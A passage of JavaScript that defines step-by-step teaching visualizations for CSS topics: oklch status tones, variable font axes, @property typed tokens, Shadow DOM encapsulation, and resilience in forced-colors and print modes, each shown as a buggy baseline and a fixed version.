                    note: "The pill background is the same color mixed down to <code>14%</code> with <code>color-mix()</code>.",
                },
                {
                    stage: stackHTML(codeHTML(css, { 4: "is-act" }), factRow("border", [{ t: "32% of --_fg", c: "is-done" }])),
                    note: "The border is a <code>32%</code> mix. Three colors now come from one number.",
                },
                {
                    stage: stackHTML(pills(all), factRow("dark page", [{ t: "7.0 to 7.6 : 1", c: "is-done" }])),
                    note: "Measured on the tinted pill in dark mode, every hue lands between <code>7.0:1</code> and <code>7.6:1</code>.",
                },
                {
                    stage: stackHTML(pills(all), factRow("light page", [{ t: "7.7 to 9.0 : 1", c: "is-done" }])),
                    note: "In light mode the range is <code>7.7:1</code> to <code>9.0:1</code>. All pass AA, with no per-hue overrides.",
                },
                {
                    stage: factRow("new tone", [{ t: "data-tone='beta'", c: "is-act" }, { t: "set one --hue", c: "is-done" }]),
                    note: "Adding a tone means one more line that sets <code>--hue</code>. Check its contrast once, then ship.",
                },
                {
                    stage: pills(all, { 0: "ok", 1: "warn", 2: "info", 3: "beta" }),
                    note: "<b>Conclusion.</b> One rule in <code>oklch()</code> with <code>light-dark()</code> and <code>color-mix()</code> gives readable status tones in both themes.",
                },
            ]);
        },
    };

    VIZ["t37-variable-fonts-scale"] = {
        title: "Variable Font Axes, Faux-Bold Prevention & unicode-range Shards",
        legend: [["lg-done", "real outlines / downloaded"], ["lg-out", "extra files or fake bold"], ["lg-act", "current step"]],
        build() {
            const shards = (marks, tags) => stackHTML(rowHTML("font shards", []), cellsHTML(["Lat", "Grk", "Cyr"], marks, tags));
            return trace([
                {
                    stage: factRow("static fonts", [{ t: "Regular", c: "is-cmp" }, { t: "Medium", c: "is-cmp" }, { t: "Semibold", c: "is-cmp" }, { t: "Bold", c: "is-cmp" }, { t: "4 downloads", c: "is-bad" }]),
                    note: "With static fonts every weight is a separate file, and nothing exists between <code>400</code> and <code>500</code>.",
                },
                {
                    stage: factRow("1 variable WOFF2", [{ t: "wght", c: "is-done" }, { t: "wdth", c: "is-done" }, { t: "slnt / ital" }, { t: "opsz" }, { t: "GRAD (custom)" }]),
                    note: "A variable font holds continuous <b>axes</b> in one file. Registered axes are lowercase; custom ones such as <code>GRAD</code> are uppercase.",
                },
                {
                    stage: codeHTML(["@font-face {", '  font-family: "InterVar";', '  src: url("inter-var.woff2") format("woff2");', "  font-weight: 100 900;  /* a range, two numbers */", "}"], { 3: "is-done" }),
                    note: "Tell the browser the whole range: <code>font-weight: 100 900</code>. One number would limit the file to that one weight.",
                },
                {
                    stage: rowHTML("weights", [{ t: "380", c: "is-done" }, { t: "450", c: "is-done" }, { t: "540", c: "is-done" }, { t: "650", c: "is-done" }, { t: "700", c: "is-done" }]),
                    note: "Now any value renders from real outlines, for example <code>380</code> for body text in dark mode or <code>540</code> for labels.",
                },
                {
                    stage: factRow("without the range", [{ t: "h2 needs 700" }, { t: "only 400 declared", c: "is-bad" }, { t: "faux bold smear", c: "is-bad" }]),
                    note: "The trap: with only <code>400</code> declared, the browser fakes bold by smearing glyphs. <code>font-synthesis: none</code> forbids faking.",
                },
                {
                    stage: stackHTML(factRow("font-weight 400 -> 700", [{ t: "glyphs get wider", c: "is-bad" }]), factRow("GRAD axis", [{ t: "strokes thicker, same width", c: "is-done" }])),
                    note: "Heavier weight widens text and nudges neighbouring tabs. The <code>GRAD</code> axis thickens strokes without changing the advance width.",
                },
                {
                    stage: stackHTML(factRow("proportional", [{ t: "1 narrow, 8 wide: jitter", c: "is-bad" }]), factRow("tabular-nums", [{ t: "equal digit widths", c: "is-done" }, { t: "slashed-zero", c: "is-done" }])),
                    note: "<code>font-variant-numeric: tabular-nums slashed-zero</code> keeps live prices still and tells <code>0</code> from <code>O</code>.",
                },
                {
                    stage: shards({ 0: "is-active", 1: "is-dim", 2: "is-dim" }, { 0: "0000+", 2: "0400+", 1: "0370+" }),
                    note: "Split the font into <code>@font-face</code> blocks with the same family name and a different <code>unicode-range</code> each.",
                },
                {
                    stage: shards({ 0: "is-done", 1: "is-dim", 2: "is-dim" }, { 0: "loaded", 1: "0 req", 2: "0 req" }),
                    note: "An English page uses only Latin characters, so only the Latin shard (about <code>22KB</code> instead of <code>180KB</code>) is requested.",
                },
                {
                    stage: factRow("recipe", [{ t: "one variable file", c: "is-done" }, { t: "100 900", c: "is-done" }, { t: "tabular-nums", c: "is-done" }, { t: "unicode-range", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Declare the full axis range, forbid faux styles, use OpenType features for data, and let <code>unicode-range</code> load only what the page needs.",
                },
            ]);
        },
    };

    VIZ["q37-var-font-axes"] = {
        title: "Variable Font Debugging: Faux Bold + Tab Jitter vs 100 900 + Reserved Width",
        legend: [["lg-out", "faux bold / shift"], ["lg-done", "true weight / no shift"], ["lg-act", "current step"]],
        options: [
            { value: "clean", label: "Optimal: font-weight: 100 900 + ::after Width Reservation" },
            { value: "faux", label: "Baseline Bug: @font-face { font-weight: 400 } + Active 700" },
        ],
        build(opt = "clean") {
            const tabs = (w1, l1, s1, x2, s2) =>
                layoutStageSVG(760, 124, "nav tabs", [
                    { x: 40, y: 38, w: w1, h: 52, label: l1, state: s1 },
                    { x: x2, y: 38, w: 150, h: 52, label: "Clusters", state: s2 },
                ]);
            if (opt === "faux") {
                const face = ["@font-face {", '  src: url("inter-var.woff2") format("woff2");', "  font-weight: 400;", "}"];
                return trace([
                    {
                        stage: codeHTML(face, { 2: "is-act" }),
                        note: "The site loads a variable font file, but <code>@font-face</code> declares a single weight.",
                    },
                    {
                        stage: stackHTML(codeHTML(face, { 2: "is-out" }), factRow("browser believes", [{ t: "this face only has 400", c: "is-bad" }])),
                        note: "The descriptor is a promise to the browser. It now believes the file has no other weight.",
                    },
                    {
                        stage: factRow("body text 400", [{ t: "matches the face", c: "is-done" }]),
                        note: "Body text at <code>400</code> looks correct, so the bug is easy to miss.",
                    },
                    {
                        stage: factRow("h2 asks for 700", [{ t: "no 700 available", c: "is-cmp" }, { t: "faux bold: glyphs smeared", c: "is-bad" }]),
                        note: "For the heading the browser draws the <code>400</code> shapes thicker by itself. The result looks blurry.",
                    },
                    {
                        stage: tabs(150, "Overview 400", "n-act", 196, "n-idle"),
                        note: "Now the navigation. <code>Overview</code> is not yet bold and <code>Clusters</code> starts right after it.",
                    },
                    {
                        stage: tabs(186, "Overview 700", "n-out", 232, "n-out"),
                        note: "The active tab switches to <code>700</code>. Its text becomes <code>6px</code> wider and pushes <code>Clusters</code> sideways (drawn enlarged).",
                    },
                    {
                        stage: factRow("two bugs", [{ t: "faux bold", c: "is-bad" }, { t: "6px tab shift", c: "is-bad" }]),
                        note: "One comes from the wrong descriptor, the other from changing the width of a flex item on click.",
                    },
                    {
                        stage: factRow("fix", [{ t: "100 900", c: "is-done" }, { t: "font-synthesis: none", c: "is-done" }, { t: "reserve bold width", c: "is-done" }]),
                        note: "<b>Conclusion.</b> A variable font needs a two-number range such as <code>font-weight: 100 900</code> in <code>@font-face</code>, or bold is faked.",
                    },
                ]);
            }
            const face = ["@font-face {", "  font-weight: 100 900;", "  font-display: swap;", "}"];
            const after = [".nav-tab::after {", '  content: attr(data-label) / "";', "  font-weight: 650;", "  block-size: 0; overflow: hidden; visibility: hidden;", "}"];
            return trace([
                {
                    stage: factRow("bugs", [{ t: "faux bold h2", c: "is-bad" }, { t: "tab shift on activate", c: "is-bad" }]),
                    note: "Two fixes are needed: give the browser the real weight range, and stop the tabs changing width.",
                },
                {
                    stage: codeHTML(face, { 1: "is-done" }),
                    note: "Fix 1: <code>font-weight: 100 900</code>. Headings now use the true outlines from the file.",
                },
                {
                    stage: stackHTML(codeHTML([".nav-tab { font-synthesis: none; }"], { 0: "is-done" }), factRow("faking", [{ t: "forbidden", c: "is-done" }])),
                    note: "<code>font-synthesis: none</code> makes sure the browser never smears or slants glyphs by itself.",
                },
                {
                    stage: stackHTML(codeHTML(after, { 1: "is-act", 2: "is-act" }), factRow("::after", [{ t: "bold copy of the label", c: "is-act" }])),
                    note: "Fix 2: each tab draws an extra copy of its own label at weight <code>650</code> from <code>data-label</code>.",
                },
                {
                    stage: stackHTML(codeHTML(after, { 3: "is-done" }), factRow("::after takes", [{ t: "width: bold", c: "is-done" }, { t: "height: 0", c: "is-done" }])),
                    note: "The copy has zero height and is hidden, so only its <b>width</b> counts. The tab is as wide as its bold form from the start.",
                },
                {
                    stage: tabs(186, "Overview 450", "n-idle", 232, "n-idle"),
                    note: "Resting state: the label is at <code>450</code> inside a box already sized for <code>650</code>.",
                },
                {
                    stage: tabs(186, "Overview 650", "n-done", 232, "n-done"),
                    note: "Activated: the label grows to <code>650</code> inside the reserved box. <code>Clusters</code> stays exactly where it was.",
                },
                {
                    stage: factRow("alternative", [{ t: "font with a GRAD axis", c: "is-act" }, { t: "thicker, same width", c: "is-done" }]),
                    note: "With a font that has a <code>GRAD</code> axis (for example Roboto Flex), strokes thicken without any width change.",
                },
                {
                    stage: factRow("result", [{ t: "true bold", c: "is-done" }, { t: "0px shift", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Declare the full axis range and reserve the bold width, and headings stay crisp while the navigation stays still.",
                },
            ]);
        },
    };

    VIZ["t38-at-property-tokens"] = {
        title: "@property Type Registration & 3-Tier Design Tokens",
        legend: [["lg-done", "typed / stable"], ["lg-act", "current step"], ["lg-out", "rejected"]],
        build() {
            const reg = ["@property --border-angle {", "  syntax: '<angle>';", "  inherits: false;", "  initial-value: 0deg;", "}"];
            const tiers = (marks) =>
                codeHTML(["--p-slate-50: #f8fafc;  --p-slate-900: #0f172a;      /* Tier 1 */", "--surface-panel: light-dark(var(--p-slate-50), var(--p-slate-900)); /* Tier 2 */", ".ds-panel { background: var(--panel-bg, var(--surface-panel)); }   /* Tier 3 */"], marks);
            return trace([
                {
                    stage: factRow("--spin: 0deg", [{ t: "just a string of tokens", c: "is-cmp" }, { t: "cannot be interpolated", c: "is-bad" }]),
                    note: "A plain custom property has no type. The browser does not know that <code>0deg</code> is an angle.",
                },
                {
                    stage: codeHTML(reg, { 1: "is-act" }),
                    note: "<code>@property</code> registers it. <code>syntax: '&lt;angle&gt;'</code> gives it a type, so it can now animate smoothly.",
                },
                {
                    stage: stackHTML(codeHTML(reg, { 2: "is-act" }), factRow("children", [{ t: "no update propagated", c: "is-done" }])),
                    note: "<code>inherits: false</code> keeps changes on this element, so descendants do not need a style recalculation.",
                },
                {
                    stage: stackHTML(codeHTML(reg, { 3: "is-act" }), factRow("--border-angle: banana", [{ t: "invalid", c: "is-bad" }, { t: "uses 0deg", c: "is-done" }])),
                    note: "An invalid value falls back to <code>initial-value</code> (with <code>inherits: false</code>), not to an earlier declaration. Use absolute values such as <code>0deg</code> or <code>0px</code>.",
                },
                {
                    stage: tiers({ 0: "is-act" }),
                    note: "Now the token tiers. <b>Tier 1</b> primitives name raw values. Components never use them directly.",
                },
                {
                    stage: tiers({ 0: "is-done", 1: "is-act" }),
                    note: "<b>Tier 2</b> semantic tokens say what a value is for, such as <code>--surface-panel</code>, and point to primitives.",
                },
                {
                    stage: tiers({ 0: "is-done", 1: "is-done", 2: "is-act" }),
                    note: "<b>Tier 3</b> component tokens such as <code>--panel-bg</code> are optional override hooks with a semantic fallback.",
                },
                {
                    stage: stackHTML(factRow("theme", [{ t: "dark", c: "is-act" }]), factRow("--surface-panel", [{ t: "#0f172a", c: "is-done" }]), factRow("component CSS", [{ t: "unchanged", c: "is-done" }])),
                    note: "In a dark scheme <code>light-dark()</code> resolves to <code>--p-slate-900</code>. The panel rule stays the same.",
                },
                {
                    stage: stackHTML(factRow("theme", [{ t: "light", c: "is-act" }]), factRow("--surface-panel", [{ t: "#f8fafc", c: "is-done" }]), factRow("component CSS", [{ t: "unchanged", c: "is-done" }])),
                    note: "Switch to light and it resolves to <code>--p-slate-50</code>. Only the semantic tier decides what changes.",
                },
                {
                    stage: factRow("system", [{ t: "typed values", c: "is-done" }, { t: "3 tiers", c: "is-done" }, { t: "theme in Tier 2 only", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>@property</code> makes a custom property typed and animatable; three token tiers let themes change without editing components.",
                },
            ]);
        },
    };

    VIZ["q38-typed-gradient-spin"] = {
        title: "Rotating Conic-Gradient Border: Untyped Snap vs @property --border-angle",
        legend: [["lg-out", "discrete jump, no visible motion"], ["lg-done", "smooth 0 to 360deg"], ["lg-act", "current step"]],
        options: [
            { value: "typed", label: "Optimal: @property --border-angle (<angle>, inherits: false)" },
            { value: "untyped", label: "Baseline Bug: Untyped --border-angle: 0deg -> 360deg" },
        ],
        build(opt = "typed") {
            const times = ["0s", "1s", "2s", "3s", "4s"];
            const clock = (values, marks) => stackHTML(rowHTML("--border-angle over time", []), cellsHTML(values, marks, times));
            if (opt === "untyped") {
                const css = [".ai-card { --border-angle: 0deg;", "  background: conic-gradient(from var(--border-angle), ...);", "  animation: borderSpin 4s linear infinite; }", "@keyframes borderSpin { to { --border-angle: 360deg; } }"];
                const q = ["?", "?", "?", "?", "?"];
                return trace([
                    {
                        stage: codeHTML(css),
                        note: "The plan: animate <code>--border-angle</code> from <code>0deg</code> to <code>360deg</code> in <code>4s</code> so the gradient border orbits the card.",
                    },
                    {
                        stage: stackHTML(codeHTML(css, { 0: "is-act" }), factRow("type", [{ t: "none: opaque tokens", c: "is-bad" }])),
                        note: "Without <code>@property</code> the value is only text. The browser cannot calculate anything between <code>0deg</code> and <code>360deg</code>.",
                    },
                    {
                        stage: clock(q, { 0: "is-active" }),
                        note: "Such values animate <b>discretely</b>: they jump once, at the halfway point. Follow the angle over one cycle.",
                    },
                    {
                        stage: clock(["0°", "0°", "?", "?", "?"], { 0: "is-dim", 1: "is-out" }),
                        note: "At <code>1s</code> (25%) the value is still <code>0deg</code>, not <code>90deg</code>.",
                    },
                    {
                        stage: clock(["0°", "0°", "360°", "?", "?"], { 0: "is-dim", 1: "is-out", 2: "is-out" }),
                        note: "At <code>2s</code> (50%) it jumps straight to <code>360deg</code>.",
                    },
                    {
                        stage: clock(["0°", "0°", "360°", "360°", "360°"], { 1: "is-out", 2: "is-out", 3: "is-out" }),
                        note: "It stays there until the cycle ends. There are only two values: <code>0deg</code> and <code>360deg</code>.",
                    },
                    {
                        stage: factRow("on screen", [{ t: "0deg looks the same as 360deg", c: "is-bad" }, { t: "border looks frozen", c: "is-bad" }]),
                        note: "Both angles draw the identical picture, so the user sees no motion at all.",
                    },
                    {
                        stage: factRow("fix", [{ t: "@property --border-angle", c: "is-done" }, { t: "syntax: '<angle>'", c: "is-done" }]),
                        note: "<b>Conclusion.</b> A custom property used inside a gradient must be registered with <code>@property</code>, or it cannot be interpolated.",
                    },
                ]);
            }
            const reg = ["@property --border-angle {", "  syntax: '<angle>';", "  inherits: false;", "  initial-value: 0deg;", "}"];
            return trace([
                {
                    stage: codeHTML(reg, { 1: "is-act" }),
                    note: "Register the property first. <code>syntax: '&lt;angle&gt;'</code> tells the browser it can calculate in-between values.",
                },
                {
                    stage: stackHTML(codeHTML(reg, { 2: "is-act" }), factRow("<h3>, <p> inside", [{ t: "not restyled each frame", c: "is-done" }])),
                    note: "<code>inherits: false</code> stops the changing angle from dirtying the card's children on every frame.",
                },
                {
                    stage: clock(["0°", "90°", "?", "?", "?"], { 0: "is-done", 1: "is-active" }),
                    note: "The same <code>4s</code> linear animation now interpolates: at <code>1s</code> the angle is <code>90deg</code>.",
                },
                {
                    stage: clock(["0°", "90°", "180°", "?", "?"], { 0: "is-done", 1: "is-done", 2: "is-active" }),
                    note: "At <code>2s</code> it is <code>180deg</code>. The bright part of the gradient is now on the opposite side.",
                },
                {
                    stage: clock(["0°", "90°", "180°", "270°", "360°"], { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-done" }),
                    note: "It passes <code>270deg</code> and reaches <code>360deg</code>, which joins <code>0deg</code> seamlessly in the next cycle.",
                },
                {
                    stage: codeHTML(["border: 1.5px solid transparent;", "background:", "  linear-gradient(#11151a, #11151a) padding-box,", "  conic-gradient(from var(--border-angle), ...) border-box;"], { 2: "is-done", 3: "is-act" }),
                    note: "Two backgrounds draw the rim: a solid one covers the inside, the conic one shows only in the transparent border. No wrapper element.",
                },
                {
                    stage: codeHTML(["@media (prefers-reduced-motion: no-preference) {", "  .ai-card { animation: borderSpin 4s linear infinite; }", "}"], { 0: "is-done" }),
                    note: "The animation is added only when the user has not asked to reduce motion. Otherwise the rim is static.",
                },
                {
                    stage: factRow("cost", [{ t: "repaints every frame", c: "is-cmp" }, { t: "one card: fine", c: "is-done" }, { t: "whole grid: rotate with transform", c: "is-act" }]),
                    note: "This runs on the main thread and repaints the card each frame. For many cards, rotate a pseudo-element with <code>transform</code> instead.",
                },
                {
                    stage: factRow("result", [{ t: "typed angle", c: "is-done" }, { t: "smooth orbit", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>@property</code> with <code>syntax: '&lt;angle&gt;'</code> and <code>inherits: false</code> gives a smooth rotating border in pure CSS.",
                },
            ]);
        },
    };

    VIZ["t39-shadow-dom-architecture"] = {
        title: "Shadow DOM Style Firewall: What Stops vs What Crosses #shadow-root",
        legend: [["lg-out", "blocked at the boundary"], ["lg-done", "intentional public contract"], ["lg-act", "current step"]],
        build() {
            const fire = (outer, inner) => panesHTML([{ title: "outer page CSS", items: outer }, { title: "<acme-alert> #shadow-root", items: inner }]);
            const kept = { text: "internal button: unchanged", cls: "is-done" };
            return trace([
                {
                    stage: panesHTML([{ title: "outer page", items: ["<acme-alert>"] }, { title: "#shadow-root", items: ["<div class=body>", "<slot>", "<button part=dismiss>"] }]),
                    note: "<code>attachShadow()</code> gives the element a private tree with its own stylesheet. Test what can cross the boundary.",
                },
                {
                    stage: fire([{ text: "button { background: red }", cls: "is-out" }], [kept]),
                    note: "A global <b>tag</b> selector does not reach inside. The internal button stays as designed.",
                },
                {
                    stage: fire([{ text: ".title { font-size: 40px }", cls: "is-out" }], [{ text: "internal .title: unchanged", cls: "is-done" }]),
                    note: "A global <b>class</b> selector is blocked too, and internal styles do not leak out to the page.",
                },
                {
                    stage: fire([{ text: "color; font-family", cls: "is-done" }], [{ text: "text inherits them", cls: "is-done" }]),
                    note: "<b>Inherited</b> properties do pass through, so the component picks up the page's typography.",
                },
                {
                    stage: fire([{ text: "acme-alert { --alert-accent: #2dd4bf }", cls: "is-done" }], [{ text: "var(--alert-accent, #f59e0b)", cls: "is-done" }]),
                    note: "Custom properties inherit as well. They are the theming API: <code>--alert-accent</code> replaces the default.",
                },
                {
                    stage: fire([{ text: "acme-alert::part(dismiss)", cls: "is-done" }], [{ text: "<button part=dismiss>: styled", cls: "is-done" }, { text: "other nodes: private", cls: "is-act" }]),
                    note: "<code>::part(dismiss)</code> reaches only a node that was published with <code>part=\"dismiss\"</code>.",
                },
                {
                    stage: fire([{ text: "<h3 slot=title> (light DOM)", cls: "is-act" }], [{ text: "::slotted([slot=title]) { margin: 0 }", cls: "is-done" }]),
                    note: "Projected content stays in the page. The shadow sheet can style its top-level element with <code>::slotted()</code>, not the elements nested inside it.",
                },
                {
                    stage: codeHTML([":host { display: flex; }", ":host([hidden]) { display: none !important; }"], { 0: "is-act", 1: "is-done" }),
                    note: "<code>:host</code> styles the element itself. Because it beats the browser's <code>[hidden]</code> rule, the second line is mandatory.",
                },
                {
                    stage: factRow("1,000 instances", [{ t: "adoptedStyleSheets = [sheet]", c: "is-act" }, { t: "1 parsed sheet", c: "is-done" }]),
                    note: "A constructed <code>CSSStyleSheet</code> is shared by all instances instead of copying a <code>&lt;style&gt;</code> tag into each.",
                },
                {
                    stage: factRow("public API", [{ t: "--tokens", c: "is-done" }, { t: "::part()", c: "is-done" }, { t: "slots", c: "is-done" }, { t: ":host([hidden])", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Shadow DOM blocks selectors in both directions and leaves a small contract open: inherited values, custom properties, parts and slots.",
                },
            ]);
        },
    };

    VIZ["q39-shadow-encapsulation"] = {
        title: "Web Component Bug: <acme-alert hidden> Still Visible vs :host([hidden]) + ::part()",
        legend: [["lg-out", "hidden broken / unstylable"], ["lg-done", "encapsulated and correct"], ["lg-act", "current step"]],
        options: [
            { value: "guarded", label: "Optimal: :host([hidden]) { display:none !important } + part='dismiss'" },
            { value: "bug", label: "Baseline Bug: Bare :host { display: flex }" },
        ],
        build(opt = "guarded") {
            if (opt === "bug") {
                const sheet = codeHTML([":host {", "  display: flex;", "  gap: 12px;", "}"], { 1: "is-act" });
                const use = "<acme-alert hidden>Quota warning</acme-alert>";
                return trace([
                    {
                        stage: sheet,
                        note: "The component author writes <code>:host { display: flex }</code> so the alert lays out in a row.",
                    },
                    {
                        stage: codeHTML([use], { 0: "is-act" }),
                        note: "An app developer adds the standard <code>hidden</code> attribute and expects the alert to disappear.",
                    },
                    {
                        stage: factRow("browser default", [{ t: "[hidden] { display: none }", c: "is-act" }]),
                        note: "<code>hidden</code> works only through a rule in the <b>user-agent</b> stylesheet.",
                    },
                    {
                        stage: stackHTML(factRow("user agent", [{ t: "display: none", c: "is-out" }]), factRow("author :host", [{ t: "display: flex (wins)", c: "is-done" }])),
                        note: "Any author declaration beats the user-agent one, so <code>display: flex</code> wins.",
                    },
                    {
                        stage: factRow("on screen", [{ t: "alert still visible", c: "is-bad" }]),
                        note: "Bug 1: the attribute is there, but the alert is still shown.",
                    },
                    {
                        stage: stackHTML(codeHTML([".app acme-alert button {", "  border-radius: 999px;", "}"], { 0: "is-out" }), factRow("internal button", [{ t: "not matched", c: "is-bad" }])),
                        note: "Bug 2: a consumer tries to round the dismiss button. Outer selectors cannot cross the shadow boundary, so nothing happens and no error is shown.",
                    },
                    {
                        stage: factRow("missing", [{ t: ":host([hidden]) guard", c: "is-bad" }, { t: "part='...' hook", c: "is-bad" }]),
                        note: "The component forgot two parts of its contract: honouring <code>hidden</code> and publishing a styling hook.",
                    },
                    {
                        stage: codeHTML([":host([hidden]) { display: none !important; }", '<button part="dismiss">Close</button>'], { 0: "is-done", 1: "is-done" }),
                        note: "<b>Conclusion.</b> Every shadow stylesheet that sets <code>:host { display: ... }</code> must also hide <code>:host([hidden])</code>.",
                    },
                ]);
            }
            const sheet = [":host { display: flex; gap: 0.75rem;", "  --_accent: var(--alert-accent, #f59e0b); }", ":host([hidden]) { display: none !important; }"];
            return trace([
                {
                    stage: factRow("bugs", [{ t: "hidden ignored", c: "is-bad" }, { t: "button unstylable", c: "is-bad" }]),
                    note: "Both fixes are made inside the component, so every consumer gets them.",
                },
                {
                    stage: codeHTML(sheet, { 2: "is-act" }),
                    note: "Fix 1: add a <code>:host([hidden])</code> rule that sets <code>display: none</code>.",
                },
                {
                    stage: stackHTML(codeHTML(["<acme-alert hidden>Quota warning</acme-alert>"], { 0: "is-act" }), factRow("on screen", [{ t: "gone", c: "is-done" }])),
                    note: "The attribute works again. Removing <code>hidden</code> brings the flex layout back.",
                },
                {
                    stage: codeHTML(sheet, { 1: "is-act" }),
                    note: "The accent is read from <code>--alert-accent</code>, with amber <code>#f59e0b</code> as the default.",
                },
                {
                    stage: stackHTML(codeHTML(["acme-alert { --alert-accent: #2dd4bf; }"], { 0: "is-done" }), factRow("left border", [{ t: "teal", c: "is-done" }])),
                    note: "A consumer themes it from outside. The custom property inherits through the shadow boundary.",
                },
                {
                    stage: codeHTML(['<div class="body"><slot name="title"></slot><slot></slot></div>', '<button part="dismiss" type="button">Close</button>'], { 1: "is-act" }),
                    note: "Fix 2: publish the button with <code>part=\"dismiss\"</code>. The wrapper <code>div</code> stays private.",
                },
                {
                    stage: stackHTML(codeHTML(["acme-alert::part(dismiss) { border-radius: 999px; }"], { 0: "is-done" }), factRow("button", [{ t: "rounded", c: "is-done" }])),
                    note: "Consumers can now round exactly that button, without knowing the internal structure.",
                },
                {
                    stage: factRow("1,000 alerts", [{ t: "adoptedStyleSheets", c: "is-act" }, { t: "1 parsed sheet", c: "is-done" }]),
                    note: "All instances share one constructed stylesheet, so the rules are parsed once.",
                },
                {
                    stage: factRow("contract", [{ t: "hidden works", c: "is-done" }, { t: "token theming", c: "is-done" }, { t: "::part hook", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Guard <code>:host([hidden])</code>, theme through custom properties and expose only chosen <code>part</code> names.",
                },
            ]);
        },
    };

    VIZ["t40-forced-colors-print"] = {
        title: "Resilience in forced-colors: active (Windows Contrast Themes) & @media print",
        legend: [["lg-out", "stripped / clipped"], ["lg-done", "survives"], ["lg-act", "current step"]],
        build() {
            const head = ["author CSS", "normal theme", "forced colors"];
            const data = [["outline:none + box-shadow", "glow", "INVISIBLE"], ["outline: 2px transparent", "glow only", "system ring"], ["card: background only", "subtle card", "INVISIBLE"], ["card: 1px transparent", "seamless", "visible border"]];
            const table = (n, marks) => dataGridHTML([head, ...data.slice(0, n)], { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", ...marks });
            const sheets = (marks, tags) => cellsHTML(["p1", "p2", "p3", "p4"], marks, tags);
            return trace([
                {
                    stage: factRow("forced-colors: active", [{ t: "Canvas" }, { t: "CanvasText" }, { t: "Highlight" }, { t: "ButtonFace" }, { t: "GrayText" }]),
                    note: "In a Windows contrast theme the browser replaces author colors with the user's <b>system colors</b> and removes <code>box-shadow</code>.",
                },
                {
                    stage: table(1, { "1,2": "is-out" }),
                    note: "A focus ring made of <code>box-shadow</code> with <code>outline: none</code> disappears completely. Keyboard users lose their place.",
                },
                {
                    stage: table(2, { "1,2": "is-out", "2,2": "is-done" }),
                    note: "Write <code>outline: 2px solid transparent</code> instead. It is invisible normally, and the forced palette paints it in a system color.",
                },
                {
                    stage: table(3, { "1,2": "is-out", "2,2": "is-done", "3,2": "is-out" }),
                    note: "A card drawn only with <code>background-color</code> merges into the flat <code>Canvas</code> background.",
                },
                {
                    stage: table(4, { "1,2": "is-out", "2,2": "is-done", "3,2": "is-out", "4,2": "is-done" }),
                    note: "A <code>1px solid transparent</code> border gives the card a real edge that shows up only when needed.",
                },
                {
                    stage: stackHTML(codeHTML([".app-shell { block-size: 100dvh; overflow: hidden; }"], { 0: "is-out" }), sheets({ 0: "is-done", 1: "is-out", 2: "is-out", 3: "is-out" }, { 0: "printed", 1: "cut", 2: "cut", 3: "cut" })),
                    note: "Printing has its own trap. A fixed-height scrolling shell is one box of screen height, so only page 1 prints.",
                },
                {
                    stage: stackHTML(codeHTML(["@media print {", "  .app-shell, main { display: block; block-size: auto !important;", "                     overflow: visible !important; }", "}"], { 1: "is-done", 2: "is-done" }), sheets({ 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" })),
                    note: "Inside <code>@media print</code> return to normal block flow. All pages of the report now print.",
                },
                {
                    stage: factRow("print styles", [{ t: "hide nav and buttons", c: "is-done" }, { t: "black on white", c: "is-done" }, { t: "@page { margin: 18mm }", c: "is-done" }]),
                    note: "Remove screen chrome and switch dark themes to black ink on white paper.",
                },
                {
                    stage: codeHTML(["h1, h2, h3, h4 { break-after: avoid; }", ".card, pre, figure, tr { break-inside: avoid; }"], { 0: "is-done", 1: "is-done" }),
                    note: "These two rules keep a heading with its text, and stop cards, code blocks and table rows being cut across pages.",
                },
                {
                    stage: factRow("test both", [{ t: "forced-colors emulation", c: "is-done" }, { t: "print preview", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Give controls transparent borders and outlines, unclip the layout for print, and check both modes before shipping.",
                },
            ]);
        },
    };

    VIZ["q40-forced-colors-switch"] = {
        title: "Custom Toggle Switch in Windows Contrast Themes: Invisible vs System-Color Safe",
        legend: [["lg-out", "invisible"], ["lg-done", "visible"], ["lg-act", "current step"]],
        options: [
            { value: "resilient", label: "Optimal: transparent Border/Outline + Highlight System Colors" },
            { value: "invisible", label: "Baseline Bug: Color-Only Track/Thumb + outline: none" },
        ],
        build(opt = "resilient") {
            const sw = (title, track, ts, thumb, hs, ringState) => {
                const boxes = [
                    { x: 250, y: 36, w: 260, h: 70, label: "", state: ts },
                    { x: thumb, y: 46, w: 90, h: 50, label: "thumb", state: hs },
                ];
                if (ringState) boxes.unshift({ x: 238, y: 26, w: 284, h: 90, label: "", state: ringState });
                return stackHTML(layoutStageSVG(760, 138, title, boxes), factRow("shows", [{ t: track, c: ts === "n-out" ? "is-bad" : "is-done" }]));
            };
            if (opt === "invisible") {
                return trace([
                    {
                        stage: sw("normal theme, checked", "#2dd4bf, visible", "n-done", 410, "n-act"),
                        note: "A custom switch: the track and thumb are drawn with <code>background-color</code> only. It looks fine in the normal theme.",
                    },
                    {
                        stage: sw("normal theme, focused", "box-shadow glow", "n-done", 410, "n-act", "n-act"),
                        note: "Focus is shown with <code>outline: none</code> and a <code>box-shadow</code> ring.",
                    },
                    {
                        stage: factRow("forced-colors: active", [{ t: "author backgrounds replaced", c: "is-bad" }, { t: "box-shadow removed", c: "is-bad" }]),
                        note: "The user turns on a Windows contrast theme. The browser now overrides the styles the switch depends on.",
                    },
                    {
                        stage: sw("contrast theme: track", "Canvas = page background", "n-out", 410, "n-act"),
                        note: "The track takes the <code>Canvas</code> color and has no border, so it vanishes into the page.",
                    },
                    {
                        stage: sw("contrast theme: thumb too", "track and thumb: Canvas", "n-out", 410, "n-out"),
                        note: "The thumb gets <code>Canvas</code> as well. Nothing is left of the switch.",
                    },
                    {
                        stage: factRow("checked?", [{ t: "#2dd4bf gone", c: "is-bad" }, { t: "ON and OFF look the same", c: "is-bad" }]),
                        note: "The state was shown by color and by the thumb position. Neither is visible any more.",
                    },
                    {
                        stage: factRow("Tab key", [{ t: "box-shadow stripped", c: "is-bad" }, { t: "outline: none", c: "is-bad" }, { t: "no focus ring", c: "is-bad" }]),
                        note: "A keyboard user cannot even see that the switch has focus.",
                    },
                    {
                        stage: factRow("fix", [{ t: "transparent border", c: "is-done" }, { t: "transparent outline", c: "is-done" }, { t: "Highlight", c: "is-done" }]),
